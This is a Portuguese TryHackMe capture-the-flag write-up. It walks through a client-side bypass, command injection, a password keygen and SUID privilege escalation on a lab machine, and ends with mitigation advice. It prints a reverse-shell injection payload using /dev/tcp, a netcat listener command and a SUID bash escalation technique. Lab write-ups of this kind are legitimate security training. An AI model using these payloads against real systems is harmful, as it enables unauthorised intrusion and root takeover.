# 🎮 TryHackMe - Side Quest 1: The Unwinnable Game

Write-up do desafio **The Unwinnable Game** ([SQ1 - Side Quest 1](https://tryhackme.com/room/sq1-the-unwinnable-game-se4d)) no TryHackMe, envolvendo **Client-Side Bypass**, **Command Injection**, **Análise de Código (Keygen)** e **Escalação de Privilégios em Linux**.

> ⚠️ **Nota:** Todas as flags (`THM{...}`) foram censuradas nas capturas de tela para respeitar as diretrizes da plataforma e evitar *spoilers*.

---

## 1️⃣ Reconhecimento (Nmap)
A varredura inicial identificou duas portas abertas:
- `22/tcp` — OpenSSH 9.6p1
- `31337/tcp` — Servidor HTTP Python (Werkzeug 3.1.9)

![Varredura Nmap](images/01-nmap-scan.png)

---

## 2️⃣ Client-Side Bypass (Scoreboard)
Ao acessar `http://<IP>:31337`, havia um jogo configurado para ser "invencível". Inspecionando o código/console do navegador, foi possível chamar diretamente a função `submitScore(1000);` para desbloquear a rota `/vault`.

![Client-Side Bypass](images/02-client-side-bypass.png)

---

## 3️⃣ Command Injection & Reverse Shell
Na página `/vault`, o campo **File recovery** repassava a entrada do usuário diretamente para o script `/opt/cypher-stream/recover.sh` sem sanitização, permitindo **Command Injection** (`; bash -c "bash -i >& /dev/tcp/<IP>/4444 0>&1"`).

Com um listener `nc -lvnp 4444` ativo, foi obtido acesso inicial como usuário `relay`.

![Command Injection e Reverse Shell](images/03-command-injection-shell.png)

---

## 4️⃣ Movimento Lateral (`relay` → `operator`)
Enumerando `/opt/cypher-stream/`, foi encontrado o script `keygen.py`, que gerava a senha do usuário `operator` de forma determinística a partir do `hostname` + um salt fixo (`ROTATION_SALT`). Executando o script, a senha foi revelada.

![Análise do keygen.py](images/04-keygen-salt.png)

---

## 5️⃣ Escalação de Privilégios (`operator` → `root`)
No diretório do usuário `operator`, o arquivo `~/README` indicava que scripts colocados em `~/maintenance/` eram executados automaticamente com privilégios de `root`.

Foi criado o script `~/maintenance/pwn.sh` para copiar `/bin/bash` para `/tmp/rootbash` com o bit **SUID** (`chmod 4755`).

![Criação do payload em maintenance](images/05-operator-maintenance.png)

Executando `/tmp/rootbash -p`, foi obtido acesso `euid=0(root)`.

![Acesso Root](images/06-root-escalation.png)

---

## 🛡️ Mitigação
- **Nunca confiar em validações client-side:** Pontuações e estados de jogo devem ser validados no servidor.
- **Prevenir Command Injection:** Evitar concatenar entrada do usuário em comandos de shell; usar listas de argumentos seguras ou APIs nativas.
- **Não usar segredos/salts fixos em código:** Gerar senhas aleatórias seguras e armazená-las com controle de acesso adequado.
- **Princípio do menor privilégio:** Evitar scripts agendados que executam arquivos de diretórios graváveis por usuários não-root.
